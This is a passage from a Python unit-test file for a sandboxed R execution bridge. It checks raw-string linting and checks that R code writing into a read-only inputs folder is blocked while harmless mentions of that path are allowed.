    assert res["error"]["kind"] == "policy_blocked"


def test_r_wave1b_raw_string_lint_and_writelines_no_false_positive(tmp_path: Path) -> None:
    inputs = tmp_path / "inputs"
    outputs = tmp_path / "outputs"
    inputs.mkdir()
    outputs.mkdir()

    fake_exe = _make_fake_rscript(tmp_path)
    bridge = RBridge(
        workspace_inputs=inputs,
        workspace_outputs=outputs,
        custom_r_path=str(fake_exe),
    )

    # R 4.0+ raw string 内含未配对引号与括号，lint 应报 clean=True
    lint_res = bridge.r_lint_script(code='msg <- r"(quote " and ( paren)"\nmsg2 <- R"--[hello " ) world]--"\n')
    assert lint_res["ok"] is True
    assert lint_res["clean"] is True

    # writeLines 第 1 参文本内容含 inputs 路径，写入 outputs 或 stdout 不应误杀
    allowed_cases = [
        'writeLines("../inputs/panel.csv", con = "r/manifest.txt")',
        'writeLines("../inputs/panel.csv", "r/manifest.txt")',
        'writeLines("../inputs/panel.csv")',
        '"../inputs/panel.csv" |> writeLines("r/manifest.txt")',
    ]
    for code in allowed_cases:
        res = bridge.r_run(code=code)
        assert res["ok"] is True, f"unexpected false positive for: {code} -> {res.get('error')}"

    # writeLines 与普通写函数（含参数前缀部分匹配 f=/d=/desc=/op=）真正写入 inputs 时必须继续拦截
    blocked_cases = [
        'writeLines("hi", "../inputs/note.txt")',
        'writeLines("hi", con = "../inputs/note.txt")',
        'writeLines("hi", c = "../inputs/note.txt")',
        'writeLines(text = "hi", "../inputs/note.txt")',
        '"hi" |> writeLines("../inputs/note.txt")',
        'write.csv(df, f = "../inputs/raw.csv")',
        'setwd(d = "../inputs")',
        'file(desc = "../inputs/x.txt", op = "w")',
    ]
    for code in blocked_cases:
        res = bridge.r_run(code=code)
        assert res["ok"] is False, f"expected readonly block for: {code}"
        assert res["error"]["kind"] == "policy_blocked"

